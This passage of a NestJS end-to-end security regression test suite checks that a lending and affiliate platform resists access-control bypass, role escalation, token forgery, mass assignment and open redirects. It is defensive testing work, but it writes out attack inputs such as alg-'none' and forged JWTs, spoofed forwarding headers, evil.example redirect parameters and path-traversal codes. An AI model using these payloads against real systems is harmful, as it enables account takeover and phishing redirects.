// Must run before AppModule is imported: pino reads LOG_LEVEL when the module is evaluated. The log-capture test below
// needs real request logging; output is captured (not printed) by the stdout spy installed in beforeAll.
process.env.LOG_LEVEL = 'info';

import 'reflect-metadata';
import { INestApplication } from '@nestjs/common';
import request from 'supertest';
import { ThrottlerStorage } from '@nestjs/throttler';
import { createHmac, randomUUID } from 'node:crypto';
import { inventory } from '../../src/common/route-inventory';
import { SignedUrlService } from '../../src/common/files/signed-url.service';
import { PrismaService } from '../../src/infrastructure/database/prisma.service';
import { SimulatorSms } from '../../src/integrations/simulators';
import { CommissionsService } from '../../src/modules/commissions/commissions.service';
import {
  auth,
  bootApp,
  consentsAll,
  customerLogin,
  login,
  makeStaff,
  newPhone,
  PASSWORD,
  resetData,
  seedConsent,
  totp,
} from './helpers';
import { Fixtures } from './fixtures';

/**
 * Adversarial regression suite. Every test asserts the SECURE behaviour; each one fails if the matching control is
 * removed. Findings that were real vulnerabilities are tagged SA-n and documented in docs/security/SECURITY_REVIEW.md.
 */
describe('security audit (adversarial regression, e2e)', () => {
  let app: INestApplication;
  let prisma: PrismaService;
  let f: Fixtures;
  const srv = () => app.getHttpServer();
  const api = (
    m: 'get' | 'post' | 'put' | 'patch' | 'delete',
    path: string,
    token?: string,
    body?: object,
  ) => f.api(m, path, token, body);

  // ───────── captured pino output (pino-http writes JSON lines to process.stdout) ─────────
  const logBuf: string[] = [];
  const realStdoutWrite = process.stdout.write.bind(process.stdout);

  beforeAll(async () => {
    (process.stdout as unknown as { write: unknown }).write = (
      chunk: unknown,
      ...rest: unknown[]
    ): boolean => {
      const text = typeof chunk === 'string' ? chunk : Buffer.from(chunk as Uint8Array).toString();
      if (text.startsWith('{"level"')) {
        logBuf.push(text);
        const cb = rest.find((r) => typeof r === 'function') as (() => void) | undefined;
        cb?.();
        return true;
      }
      return (realStdoutWrite as (...a: unknown[]) => boolean)(chunk, ...rest);
    };
    ({ app, prisma } = await bootApp());
    f = new Fixtures(app, prisma);
  });
  beforeEach(async () => {
    await resetData(prisma);
    await seedConsent(app);
  });
  afterAll(async () => {
    (process.stdout as unknown as { write: unknown }).write = realStdoutWrite;
    await app.close();
  });

  // Rate-limit counters are per route+IP and live for 60 s; these run first so no earlier test has used the buckets.
  describe('rate limiting (anonymous, security-sensitive routes)', () => {
    const resetThrottle = () => {
      const st = app.get(ThrottlerStorage) as unknown as {
        storage: Map<string, unknown>;
        hitExpirations: Map<string, unknown>;
      };
      st.storage.clear();
      st.hitExpirations.clear();
    };
    async function burst(envKey: string, limit: number, fire: (i: number) => request.Test) {
      resetThrottle();
      const prev = process.env[envKey];
      process.env[envKey] = String(limit);
      try {
        const codes: number[] = [];
        for (let i = 0; i < limit + 3; i++) codes.push((await fire(i)).status);
        return codes;
      } finally {
        process.env[envKey] = prev;
        resetThrottle();
      }
    }

    it('staff login is throttled per client, and a spoofed X-Forwarded-For does not buy a fresh budget', async () => {
      const codes = await burst('THROTTLE_LOGIN_PER_MINUTE', 3, (i) =>
        request(srv())
          .post('/api/v1/auth/login')
          .set('X-Forwarded-For', `198.51.100.${i + 1}`)
          .send({ email: 'nobody@example.test', password: 'wrong-wrong-12' }),
      );
      expect(codes.slice(0, 3)).toEqual([401, 401, 401]);
      expect(codes.slice(3)).toEqual([429, 429, 429]);
    });

    it('publisher login, refresh and customer OTP request/verify are throttled', async () => {
      const pl = await burst('THROTTLE_LOGIN_PER_MINUTE', 3, () =>
        request(srv())
          .post('/api/v1/portal/auth/login')
          .send({ email: 'nobody@example.test', password: 'wrong-wrong-12' }),
      );
      expect(pl.at(-1)).toBe(429);
      const rf = await burst('THROTTLE_LOGIN_PER_MINUTE', 3, () =>
        request(srv()).post('/api/v1/auth/refresh').set('Cookie', 'refresh_token=nope'),
      );
      expect(rf.slice(0, 3)).toEqual([401, 401, 401]);
      expect(rf.at(-1)).toBe(429);
      const otp = await burst('THROTTLE_LOGIN_PER_MINUTE', 3, () =>
        request(srv()).post('/api/v1/customer/auth/otp/request').send({ phone: newPhone() }),
      );
      expect(otp.slice(0, 3)).toEqual([200, 200, 200]);
      expect(otp.at(-1)).toBe(429);
      const ver = await burst('THROTTLE_LOGIN_PER_MINUTE', 3, () =>
        request(srv())
          .post('/api/v1/customer/auth/otp/verify')
          .send({ phone: newPhone(), code: '123456' }),
      );
      expect(ver.slice(0, 3)).toEqual([401, 401, 401]);
      expect(ver.at(-1)).toBe(429);
    });

    it('the public lead form is throttled', async () => {
      const w = await f.world();
      const codes = await burst('THROTTLE_LEAD_PER_MINUTE', 2, () =>
        request(srv()).post('/api/v1/leads').send({
          productSlug: w.product.slug,
          name: 'Rate Test',
          phone: newPhone(),
          consents: consentsAll(),
        }),
      );
      expect(codes.slice(0, 2)).toEqual([202, 202]);
      expect(codes.at(-1)).toBe(429);
    });
  });

  // ───────── helpers ─────────
  /** A staff user whose only permissions are exactly `perms` (custom role), logged in with fresh MFA. */
  async function staffWith(perms: string[]) {
    const u = await makeStaff(prisma, []);
    const role = await prisma.role.create({
      data: { key: `sa${Math.random().toString(36).slice(2, 9)}`, name: 'sa' },
    });
    const rows = await prisma.permission.findMany({ where: { key: { in: perms } } });
    expect(rows).toHaveLength(perms.length);
    await prisma.rolePermission.createMany({
      data: rows.map((p) => ({ roleId: role.id, permissionId: p.id })),
    });
    await prisma.userRole.create({ data: { userId: u.id, roleId: role.id } });
    const s = await login(app, u.email);
    return { id: u.id, token: s.accessToken, secret: s.secret, roleId: role.id, email: u.email };
  }
  const uuid = () => randomUUID();
  const pdf = Buffer.from('%PDF-1.4\n1 0 obj<<>>endobj\ntrailer<<>>\n%%EOF');
  const profile = {
    method: 'BANK',
    beneficiaryName: 'Rahul Sharma',
    account: '123456789012',
    ifsc: 'HDFC0001234',
    password: PASSWORD,
  };
  const fixedRule = {
    name: 'Fixed PC',
    trigger: 'PARTNER_CONFIRMED',
    model: 'FIXED',
    fixedMinor: 60_000,
  };

  /** Customer + lead + application (with a required `pan` document slot). */
  async function customerWithApplication(w: Awaited<ReturnType<Fixtures['world']>>) {
    await prisma.product.update({
      where: { id: w.product.id },
      data: { documentsRequired: ['pan'] },
    });
    const phone = newPhone();
    const cust = await customerLogin(app, phone);
    const customer = await prisma.customer.findUniqueOrThrow({
      where: { publicId: cust.customer.publicId },
    });
    const body = {
      productSlug: w.product.slug,
      name: 'Asha Verma',
      phone,
      city: 'Pune',
      consents: consentsAll(),
    };
    const ref = (await api('post', '/leads', undefined, body).expect(202)).body.data
      .reference as string;
    const lead = await prisma.lead.update({
      where: { publicId: ref },
      data: { customerId: customer.id },
    });
    await f.toPartnerPhase(ref, w);
    await f
      .partnerEvent(w.partner.publicId, {
        eventId: `evt-${randomUUID().slice(0, 12)}`,
        type: 'APPLICATION_STARTED',
        leadRef: ref,
      })
      .expect(202);
    await f.drain();
    const application = await prisma.application.findFirstOrThrow({
      where: { leadId: lead.id },
      include: { documents: true },
    });
    return { cust, customer, application, phone };
  }

  /** Publisher A with a released commission (optionally a verified payout profile); B is a second approved participant. */
  async function fundedPublisher(verified = false) {
    const w = await f.world({ holdDays: 0 });
    await f.rule(fixedRule);
    const c = await f.campaign(w);
    const a = await f.publisher();
    const b = await f.publisher();
    await f.join(c, a);
    await f.join(c, b);
    await f.confirmedDeal(w, c, a);
    await prisma.commission.updateMany({
      where: { status: 'CONFIRMED' },
      data: { holdUntil: new Date(Date.now() - 1000) },
    });
    await app.get(CommissionsService).release((await prisma.commission.findFirstOrThrow()).id);
    if (verified) {
      await api('post', '/portal/payout-profile', a.token, profile).expect(201);
      const fin = await f.staff(['finance_manager']);
      await api('post', `/admin/payout-profiles/${a.p.id}/verify`, fin.token, {
        verdict: 'VERIFIED',
      }).expect(200);
    }
    return { w, c, a, b };
  }

  // ═════════════════════ 1. cross-customer access (BOLA) ═════════════════════
  describe('cross-customer access', () => {
    it("customer B cannot read, cancel, upload to or fulfil requests on customer A's application", async () => {
      const w = await f.world();
      const sa = await f.staff(['super_admin']);
      const { cust: a, application } = await customerWithApplication(w);
      const b = await customerLogin(app, newPhone());
      const info = await api(
        'post',
        `/admin/applications/${application.id}/info-requests`,
        sa.token,
        { message: 'Please send your PAN again' },
      ).expect(201);

      const mine = await api('get', '/me/applications', a.token).expect(200);
      expect(mine.body.data).toHaveLength(1); // control: the owner does see it
      expect((await api('get', '/me/applications', b.token).expect(200)).body.data).toEqual([]);

      await api('post', `/me/applications/${application.publicId}/cancel`, b.token).expect(404);
      await request(srv())
        .post(`/api/v1/me/applications/${application.publicId}/documents/pan`)
        .set(auth(b.token))
        .attach('file', pdf, { filename: 'pan.pdf' })
        .expect(404);
      await api(
        'post',
        `/me/applications/${application.publicId}/info-requests/${info.body.data.id}/fulfil`,
        b.token,
      ).expect(404);

      const after = await prisma.application.findUniqueOrThrow({ where: { id: application.id } });
      expect(after.status).toBe(application.status);
      expect(
        (
          await prisma.applicationInfoRequest.findUniqueOrThrow({
            where: { id: info.body.data.id },
          })
        ).status,
      ).toBe('OPEN');
      expect(
        (await prisma.applicationDocument.findFirstOrThrow({ where: { docType: 'pan' } }))
          .storageKey,
      ).toBeNull();
      // control: the owner can still act
      await request(srv())
        .post(`/api/v1/me/applications/${application.publicId}/documents/pan`)
        .set(auth(a.token))
        .attach('file', pdf, { filename: 'pan.pdf' })
        .expect(201);
    });

    it('saved products, privacy requests and tickets are private to their owner', async () => {
      const w = await f.world();
      const a = await customerLogin(app, newPhone());
      const b = await customerLogin(app, newPhone());
      await api('put', `/me/saved-products/${w.product.slug}`, a.token).expect(200);
      expect((await api('get', '/me/saved-products', a.token).expect(200)).body.data).toHaveLength(
        1,
      );
      expect((await api('get', '/me/saved-products', b.token).expect(200)).body.data).toEqual([]);
      // B "unsaving" the same slug must not remove A's row
      await api('delete', `/me/saved-products/${w.product.slug}`, b.token).expect(200);
      expect((await api('get', '/me/saved-products', a.token).expect(200)).body.data).toHaveLength(
        1,
      );

      await api('post', '/me/privacy-requests', a.token, { type: 'ACCESS' }).expect(201);
      expect((await api('get', '/me/privacy-requests', b.token).expect(200)).body.data).toEqual([]);
      // B has its own independent quota for the same request type
      await api('post', '/me/privacy-requests', b.token, { type: 'ACCESS' }).expect(201);

      const t = await api('post', '/me/tickets', a.token, {
        subject: 'My loan question',
        body: 'Private details about my loan',
      }).expect(201);
      await api('get', `/me/tickets/${t.body.data.id}`, a.token).expect(200);
      await api('get', `/me/tickets/${t.body.data.id}`, b.token).expect(404);
      await api('post', `/me/tickets/${t.body.data.id}/messages`, b.token, {
        body: 'hijack',
      }).expect(404);
      expect((await api('get', '/me/tickets', b.token).expect(200)).body.data).toEqual([]);
      expect(await prisma.supportMessage.count()).toBe(1);
    });

    it('a publisher or staff token cannot use customer endpoints, and a customer token cannot use portal endpoints', async () => {
      const pub = await f.publisher();
      const staff = await f.staff(['super_admin']);
      const cust = await customerLogin(app, newPhone());
      for (const p of ['/me', '/me/applications', '/me/saved-products', '/me/tickets']) {
        await api('get', p, pub.token).expect(403);
        await api('get', p, staff.token).expect(403);
      }
      for (const p of [
        '/portal/me',
        '/portal/links',
        '/portal/commissions',
        '/portal/payouts',
        '/portal/tickets',
      ]) {
        await api('get', p, cust.token).expect(403);
        await api('get', p, staff.token).expect(403);
      }
    });
  });

  // ═════════════════════ 2. cross-publisher access ═════════════════════
  describe('cross-publisher access', () => {
    it("publisher B cannot see or touch A's links, QR codes, commissions, balance, reports or payouts", async () => {
      const { c, a, b } = await fundedPublisher(true);
      const link = (
        await api('post', '/portal/links', a.token, {
          campaignId: c.id,
          landingPageId: c.landingPages[0]!.id,
        }).expect(201)
      ).body.data;
      expect((await api('get', '/portal/links', b.token).expect(200)).body.data).toEqual([]);
      await api('get', `/portal/links/${link.id}/qr`, a.token).expect(200); // control
      await api('get', `/portal/links/${link.id}/qr`, b.token).expect(404);
      await api('delete', `/portal/links/${link.id}`, b.token).expect(404);
      expect((await prisma.trackingLink.findUniqueOrThrow({ where: { id: link.id } })).status).toBe(
        'ACTIVE',
      );

      expect(
        (await api('get', '/portal/commissions', a.token).expect(200)).body.data.length,
      ).toBeGreaterThan(0);
      expect((await api('get', '/portal/commissions', b.token).expect(200)).body.data).toEqual([]);
      const bal = await api('get', '/portal/balance', b.token).expect(200);
      expect(JSON.stringify(bal.body)).not.toMatch(/60000/);
      expect((await api('get', '/portal/reports/leads', b.token).expect(200)).body.data).toEqual(
        [],
      );

      const pay = (await api('post', '/portal/payouts', a.token).expect(201)).body.data;
      expect((await api('get', '/portal/payouts', b.token).expect(200)).body.data).toEqual([]);
      await api('post', `/portal/payouts/${pay.id}/cancel`, b.token).expect(404);
      expect(
        (await prisma.payoutRequest.findUniqueOrThrow({ where: { publicId: pay.id } })).status,
      ).toBe('REQUESTED');
      // B has nothing payable and no profile: cannot create money out of thin air
      await api('post', '/portal/payouts', b.token).expect(409);
      await api('post', `/portal/payouts/${pay.id}/cancel`, a.token).expect(200); // control
    });

    it("publisher B cannot submit content for, or set a URL on, A's participation", async () => {
      const w = await f.world();
      const c = await f.campaign(w);
      const a = await f.publisher();
      const b = await f.publisher();
      const partA = await f.join(c, a);
      await f.join(c, b);
      const sub = (
        await api('post', `/portal/participations/${partA.id}/content`, a.token, {
          kind: 'POST',
          contentRef: 'https://example.test/my-post',
          disclosureIncluded: true,
        }).expect(201)
      ).body.data;
      await api('post', `/portal/participations/${partA.id}/content`, b.token, {
        kind: 'POST',
        contentRef: 'https://example.test/forged',
        disclosureIncluded: true,
      }).expect(404);
      await prisma.contentSubmission.update({
        where: { id: sub.id },
        data: { status: 'APPROVED' },
      });
      await api('post', `/portal/content/${sub.id}/published-url`, b.token, {
        url: 'https://evil.example/phish',
      }).expect(404);
      await api('post', `/portal/content/${sub.id}/published-url`, a.token, {
        url: 'http://not-https.example/x',
      }).expect(400);
      expect(
        (await prisma.contentSubmission.findUniqueOrThrow({ where: { id: sub.id } })).publishedUrl,
      ).toBeNull();
      expect(await prisma.contentSubmission.count()).toBe(1);
    });

    it('publisher reports never contain personal data and no publisher id is accepted from the client', async () => {
      const w = await f.world();
      const c = await f.campaign(w);
      const a = await f.publisher();
      await f.join(c, a);
      const ref = await f.attributedLead(w, c, a);
      const rep = await api('get', '/portal/reports/leads', a.token).expect(200);
      expect(rep.body.data[0].leadRef).toBe(ref);
      expect(JSON.stringify(rep.body)).not.toMatch(/Test Lead|Pune|\b[6-9]\d{9}\b/);
      await api('get', `/portal/reports/leads?publisherId=${uuid()}`, a.token).expect(400);
      await api('post', '/portal/links', a.token, {
        campaignId: c.id,
        landingPageId: c.landingPages[0]!.id,
        publisherId: uuid(),
      }).expect(400);
    });
  });

  // ═════════════════════ 3. admin role escalation / principal separation ═════════════════════
  describe('admin privilege escalation', () => {
    it('a user without roles:assign cannot grant any role; one with it cannot grant beyond their own permissions', async () => {
      const salesRole = await prisma.role.findUniqueOrThrow({ where: { key: 'sales_agent' } });
      const noAssign = await staffWith(['users:view', 'roles:view']);
      const target = await makeStaff(prisma, []);
      const denied = await api('post', `/admin/users/${target.id}/roles`, noAssign.token, {
        roleId: salesRole.id,
      }).expect(403);
      expect(JSON.stringify(denied.body)).toMatch(/Missing permission/);

      const assigner = await staffWith(['roles:assign', 'users:view']);
      const low = await prisma.role.create({ data: { key: 'only_users_view', name: 'l' } });
      await prisma.rolePermission.create({
        data: {
          roleId: low.id,
          permissionId: (
            await prisma.permission.findUniqueOrThrow({ where: { key: 'users:view' } })
          ).id,
        },
      });
      const superRole = await prisma.role.findUniqueOrThrow({ where: { key: 'super_admin' } });
      for (const roleId of [salesRole.id, superRole.id])
        await api('post', `/admin/users/${target.id}/roles`, assigner.token, { roleId }).expect(
          403,
        );
      expect(await prisma.userRole.count({ where: { userId: target.id } })).toBe(0);
      await api('post', `/admin/users/${target.id}/roles`, assigner.token, {
        roleId: low.id,
      }).expect(201); // control
      expect(await prisma.userRole.count({ where: { userId: target.id } })).toBe(1);
      // nobody changes their own roles
      await api('post', `/admin/users/${assigner.id}/roles`, assigner.token, {
        roleId: low.id,
      }).expect(403);
    });

    it('staff creation cannot attach roles the actor could not grant (assertCanGrant)', async () => {
      const creator = await staffWith(['users:create', 'users:view']);
      const superRole = await prisma.role.findUniqueOrThrow({ where: { key: 'super_admin' } });
      const body = (roleIds: string[]) => ({
        email: `new${Math.random().toString(36).slice(2, 8)}@example.test`,
        fullName: 'New Staff',
        password: 'Another-Strong-Pass1',
        roleIds,
      });
      await api('post', '/admin/users', creator.token, body([superRole.id])).expect(403);
      expect(await prisma.user.count({ where: { fullName: 'New Staff' } })).toBe(0);
      await api('post', '/admin/users', creator.token, body([])).expect(201); // control
    });

    it('roles cannot be created or edited with permissions the actor lacks; system roles are immutable', async () => {
      const mgr = await staffWith(['roles:manage', 'roles:view', 'users:view']);
      await api('post', '/admin/roles', mgr.token, {
        key: 'sneaky_role',
        name: 'Sneaky',
        permissions: ['users:view', 'payouts:approve'],
      }).expect(403);
      expect(await prisma.role.count({ where: { key: 'sneaky_role' } })).toBe(0);
      const ok = await api('post', '/admin/roles', mgr.token, {
        key: 'fine_role',
        name: 'Fine',
        permissions: ['users:view'],
      }).expect(201);
      await api('put', `/admin/roles/${ok.body.data.id}`, mgr.token, {
        name: 'Fine',
        permissions: ['users:view', 'roles:assign'],
      }).expect(403);
      expect(await prisma.rolePermission.count({ where: { roleId: ok.body.data.id } })).toBe(1);
      const sys = await prisma.role.findUniqueOrThrow({ where: { key: 'super_admin' } });
      await api('put', `/admin/roles/${sys.id}`, mgr.token, { name: 'x', permissions: [] }).expect(
        403,
      );
      await api('delete', `/admin/roles/${sys.id}`, mgr.token).expect(403);
      // a role that is still assigned cannot be deleted from under its users
      await prisma.userRole.create({ data: { userId: mgr.id, roleId: ok.body.data.id } });
      await api('delete', `/admin/roles/${ok.body.data.id}`, mgr.token).expect(409);
    });

    it('non-staff tokens are refused on /admin/** (including case-variant paths); anonymous gets 401', async () => {
      const cust = await customerLogin(app, newPhone());
      const pub = await f.publisher();
      const paths = [
        '/admin/me',
        '/admin/users',
        '/admin/roles',
        '/admin/audit-logs',
        '/admin/audit-logs/verify',
        '/admin/leads',
        '/admin/payouts',
        '/admin/system/status',
      ];
      for (const t of [cust.token, pub.token])
        for (const p of paths) {
          const r = await request(srv()).get(`/api/v1${p}`).set(auth(t));
          expect([p, r.status]).toEqual([p, 403]);
        }
      // Express routing is case-insensitive: the "everything under /admin is staff-only" backstop must be too
      for (const t of [cust.token, pub.token]) {
        const r = await request(srv()).get('/api/v1/ADMIN/me').set(auth(t));
        expect(r.status).toBe(403);
        expect(JSON.stringify(r.body)).not.toMatch(/permissions/);
      }
      await request(srv()).get('/api/v1/admin/me').expect(401);
    });

    it('a staff member with a custom role sees exactly that role through /admin/me', async () => {
      const s = await staffWith(['users:view']);
      const me = await api('get', '/admin/me', s.token).expect(200);
      expect(me.body.data.permissions).toEqual(['users:view']);
    });
  });

  // ═════════════════════ 4. step-up enforcement on EVERY stepUp route ═════════════════════
  describe('step-up MFA', () => {
    it('every route marked stepUp answers 403 STEP_UP_REQUIRED to a session whose MFA is stale', async () => {
      const routes = inventory(app).filter((r) => r.stepUp);
      expect(routes.length).toBeGreaterThan(40);
      const admin = await makeStaff(prisma, ['super_admin']);
      const s = await login(app, admin.email);
      await prisma.userSession.updateMany({
        where: { userId: admin.id },
        data: { mfaVerifiedAt: new Date(Date.now() - 3_600_000) },
      });
      const bad: string[] = [];
      for (const r of routes) {
        const path = r.path.replace(/:[A-Za-z]+/g, (m) =>
          m === ':key' || m === ':kind' ? 'x' : uuid(),
        );
        const res = await (
          request(srv()) as unknown as Record<string, (u: string) => request.Test>
        )[r.method.toLowerCase()]!(path)
          .set(auth(s.accessToken))
          .send({});
        if (res.status !== 403 || res.body?.detail?.code !== 'STEP_UP_REQUIRED')
          bad.push(`${r.method} ${r.path} -> ${res.status}`);
      }
      expect(bad).toEqual([]);
    });

    it('a session with NO mfa timestamp never satisfies step-up', async () => {
      const admin = await makeStaff(prisma, ['super_admin']);
      const s = await login(app, admin.email);
      await prisma.userSession.updateMany({
        where: { userId: admin.id },
        data: { mfaVerifiedAt: null },
      });
      const r = await api('post', '/admin/roles', s.accessToken, {
        key: 'zzz_role',
        name: 'z',
        permissions: [],
      }).expect(403);
      expect(r.body.detail.code).toBe('STEP_UP_REQUIRED');
    });

    it('a refresh does not renew the step-up window; a wrong code cannot step up; a fresh code can', async () => {
      const admin = await makeStaff(prisma, ['super_admin']);
      const s = await login(app, admin.email);
      await prisma.userSession.updateMany({
        where: { userId: admin.id },
        data: { mfaVerifiedAt: new Date(Date.now() - 3_600_000) },
      });
      const r = await request(srv())
        .post('/api/v1/auth/refresh')
        .set('Cookie', s.cookie)
        .expect(200);
      const body = { key: 'zzz_role', name: 'z', permissions: [] };
      const denied = await api('post', '/admin/roles', r.body.accessToken, body).expect(403);
      expect(denied.body.detail.code).toBe('STEP_UP_REQUIRED');
      await request(srv())
        .post('/api/v1/auth/step-up')
        .set(auth(r.body.accessToken))
        .send({ code: '000000' })
        .expect(401);
      const up = await request(srv())
        .post('/api/v1/auth/step-up')
        .set(auth(r.body.accessToken))
        .send({ code: totp(s.secret, 30) })
        .expect(200);
      await api('post', '/admin/roles', up.body.accessToken, body).expect(201);
    });
  });

  // ═════════════════════ 5. session revocation / token forgery ═════════════════════
  describe('session revocation and token forgery', () => {
    it('refresh rotation, logout and disabling the user each kill the old access token at once', async () => {
      const u = await makeStaff(prisma, ['super_admin']);
      const a = await login(app, u.email);
      const rot = await request(srv())
        .post('/api/v1/auth/refresh')
        .set('Cookie', a.cookie)
        .expect(200);
      await api('get', '/admin/users', a.accessToken).expect(401); // rotated-out access token
      await api('get', '/admin/users', rot.body.accessToken).expect(200);
      await request(srv()).post('/api/v1/auth/logout').set(auth(rot.body.accessToken)).expect(204);
      await api('get', '/admin/users', rot.body.accessToken).expect(401);
      const cookie2 = (rot.headers['set-cookie'] as unknown as string[])[0]!.split(';')[0]!;
      await request(srv()).post('/api/v1/auth/refresh').set('Cookie', cookie2).expect(401); // revoked refresh token

      const cust = await customerLogin(app, newPhone());
      await api('get', '/me', cust.token).expect(200);
      await prisma.user.updateMany({ where: { type: 'CUSTOMER' }, data: { status: 'DISABLED' } });
      await api('get', '/me', cust.token).expect(401);
    });

    it('refresh-token reuse revokes the entire family, including the legitimate descendant', async () => {
      const u = await makeStaff(prisma, ['super_admin']);
      const a = await login(app, u.email);
      const r1 = await request(srv())
        .post('/api/v1/auth/refresh')
        .set('Cookie', a.cookie)
        .expect(200);
      const c1 = (r1.headers['set-cookie'] as unknown as string[])[0]!.split(';')[0]!;
      const r2 = await request(srv()).post('/api/v1/auth/refresh').set('Cookie', c1).expect(200);
      await request(srv()).post('/api/v1/auth/refresh').set('Cookie', a.cookie).expect(401); // attacker replays the oldest
      await api('get', '/admin/users', r2.body.accessToken).expect(401);
      expect(
        await prisma.auditLog.count({ where: { action: 'auth.refresh_reuse_detected' } }),
      ).toBe(1);
    });

    it('a suspended publisher keeps no commercial access: no links, payouts or payout-detail changes', async () => {
      const w = await f.world();
      const c = await f.campaign(w);
      const pub = await f.publisher();
      await f.join(c, pub);
      const admin = await f.staff(['super_admin']);
      await api('post', '/portal/links', pub.token, {
        campaignId: c.id,
        landingPageId: c.landingPages[0]!.id,
      }).expect(201); // control: active publishers can
      await api('post', `/admin/publishers/${pub.p.id}/suspend`, admin.token, {
        reason: 'fraud review',
      }).expect(200);
      await api('post', '/portal/links', pub.token, {
        campaignId: c.id,
        landingPageId: c.landingPages[0]!.id,
      }).expect(403);
      await api('post', '/portal/payouts', pub.token).expect(403);
      await api('post', '/portal/payout-profile', pub.token, profile).expect(403);
      expect(await prisma.payoutProfile.count()).toBe(0);
      // termination, by contrast, cuts the session itself
      await api('post', `/admin/publishers/${pub.p.id}/terminate`, admin.token, {
        reason: 'repeated violations',
      }).expect(200);
      await api('get', '/portal/me', pub.token).expect(401);
    });

    it('forged, wrong-algorithm, wrong-purpose and garbage bearer tokens are all 401', async () => {
      const u = await makeStaff(prisma, ['super_admin']);
      const l1 = await request(srv())
        .post('/api/v1/auth/login')
        .send({ email: u.email, password: PASSWORD })
        .expect(200);
      const b64 = (o: object) => Buffer.from(JSON.stringify(o)).toString('base64url');
      const none = `${b64({ alg: 'none', typ: 'JWT' })}.${b64({ sub: u.id, use: 'access', sid: uuid(), typ: 'STAFF' })}.`;
      const signingInput = `${b64({ alg: 'HS256', typ: 'JWT' })}.${b64({ sub: u.id, use: 'access', sid: uuid() })}`;
      const forged = `${signingInput}.${createHmac('sha256', 'a-completely-different-secret-value-123456').update(signingInput).digest('base64url')}`;
      for (const t of [none, forged, 'garbage', l1.body.mfaToken /* purpose "mfa" */]) {
        const r = await request(srv())
          .get('/api/v1/admin/users')
          .set('Authorization', `Bearer ${t}`);
        expect([t.slice(0, 12), r.status]).toEqual([t.slice(0, 12), 401]);
      }
      await request(srv()).get('/api/v1/admin/users').set('Authorization', 'Basic abc').expect(401);
    });

    it('MFA enrolment is refused for an already enrolled account, and a wrong code is refused', async () => {
      const u = await makeStaff(prisma, ['super_admin']);
      await login(app, u.email);
      const l = await request(srv())
        .post('/api/v1/auth/login')
        .send({ email: u.email, password: PASSWORD })
        .expect(200);
      expect(l.body.mfa).toBe('VERIFY');
      await request(srv())
        .post('/api/v1/auth/mfa/enroll')
        .send({ mfaToken: l.body.mfaToken })
        .expect(403);
      await request(srv())
        .post('/api/v1/auth/mfa/verify')
        .send({ mfaToken: l.body.mfaToken, code: '000000' })
        .expect(401);
    });
  });

  // ═════════════════════ 6. mass assignment / idempotency ═════════════════════
  describe('mass assignment and idempotency', () => {
    it('unknown or server-owned fields are refused with 400 on public, customer, portal and staff writes', async () => {
      const w = await f.world();
      const cust = await customerLogin(app, newPhone());
      const pub = await f.publisher();
      const base = {
        productSlug: w.product.slug,
        name: 'Mass Test',
        phone: newPhone(),
        consents: consentsAll(),
      };
      await api('post', '/leads', undefined, base).expect(202); // control
      for (const extra of [
        { status: 'CONVERTED' },
        { assignedUserId: uuid() },
        { customerId: uuid() },
        { source: 'ADMIN' },
      ])
        await api('post', '/leads', undefined, { ...base, phone: newPhone(), ...extra }).expect(
          400,
        );
      for (const extra of [
        { phoneHash: 'x' },
        { id: 'cus_x' },
        { marketingOptIn: true },
        { userId: uuid() },
      ])
        await api('patch', '/me', cust.token, { fullName: 'Valid Name', ...extra }).expect(400);
      await api('patch', '/me', cust.token, { fullName: 'Valid Name' }).expect(200); // control
      await api('post', '/me/tickets', cust.token, {
        subject: 'Hello there',
        body: 'Some body text',
        requesterUserId: uuid(),
        status: 'RESOLVED',
        priority: 1,
      }).expect(400);
      await api('post', '/portal/links', pub.token, {
        campaignId: uuid(),
        landingPageId: uuid(),
        status: 'ACTIVE',
      }).expect(400);
      await api('post', '/portal/register', undefined, {
        type: 'AFFILIATE',
        email: 'mass@example.test',
        password: 'Another-Strong-Pass1',
        displayName: 'Mass',
        phone: newPhone(),
        acceptTerms: true,
        termsVersion: '2026-01',
        status: 'ACTIVE',
      }).expect(400);
      expect(await prisma.publisher.count({ where: { displayName: 'Mass' } })).toBe(0);
    });

    it('payout amounts are derived from the ledger, never from the request body', async () => {
      const { a } = await fundedPublisher(true);
      const r = await api('post', '/portal/payouts', a.token, { amountMinor: 999_999_999 });
      if (r.status === 201) expect(r.body.data.amountMinor).toBe('60000');
      else {
        expect(r.status).toBe(400);
        expect(await prisma.payoutRequest.count()).toBe(0);
      }
    });

    it('lead submission is idempotent per Idempotency-Key and malformed keys are refused', async () => {
      const w = await f.world();
      const body = {
        productSlug: w.product.slug,
        name: 'Idem Test',
        phone: newPhone(),
        consents: consentsAll(),
      };
      const key = 'idem-' + randomUUID();
      const send = () =>
        request(srv()).post('/api/v1/leads').set('Idempotency-Key', key).send(body);
      const r1 = await send();
      const r2 = await send();
      expect([r1.status, r2.status]).toEqual([202, 202]);
      expect(r2.body.data.reference).toBe(r1.body.data.reference);
      expect(await prisma.lead.count()).toBe(1);
      await request(srv())
        .post('/api/v1/leads')
        .set('Idempotency-Key', 'short')
        .send(body)
        .expect(400);
      await request(srv())
        .post('/api/v1/leads')
        .set('Idempotency-Key', 'has spaces and <b>html</b> xx')
        .send(body)
        .expect(400);
    });

    it('concurrent payout requests reserve the balance exactly once', async () => {
      const { a } = await fundedPublisher(true);
      const rs = await Promise.all(
        [1, 2, 3, 4, 5].map(() => api('post', '/portal/payouts', a.token)),
      );
      expect(rs.filter((r) => r.status === 201)).toHaveLength(1);
      expect(await prisma.payoutRequest.count()).toBe(1);
    });
  });

  // ═════════════════════ 7. open redirect ═════════════════════
  describe('open redirect', () => {
    it('/r/:code ignores every caller-supplied destination: Location comes only from the stored landing path', async () => {
      const w = await f.world();
      const c = await f.campaign(w);
      const pub = await f.publisher();
      await f.join(c, pub);
      const link = (
        await api('post', '/portal/links', pub.token, {
          campaignId: c.id,
          landingPageId: c.landingPages[0]!.id,
        }).expect(201)
      ).body.data;
      const base = new URL(link.url).origin;
      const attacks = [
        '?to=https://evil.example',
        '?url=//evil.example&redirect=https://evil.example&next=//evil.example&return=https://evil.example',
        '?fin_ref=x&utm_source=https://evil.example&path=//evil.example',
        '?landing=/\\evil.example',
      ];
      for (const q of attacks) {
        const r = await request(srv()).get(`/r/${link.code}${q}`).redirects(0).expect(302);
        const loc = new URL(r.headers.location as string);
        expect(loc.origin).toBe(base);
        expect(loc.pathname).toBe('/personal-loan');
        expect(loc.toString()).not.toMatch(/evil/);
      }
      // malformed / unknown codes land on the site root, never on an attacker-chosen target
      for (const code of [
        '..%2F..%2Fetc',
        'a'.repeat(40),
        'http:%2f%2fevil.example',
        'ZZZZZZZZZZ',
      ]) {
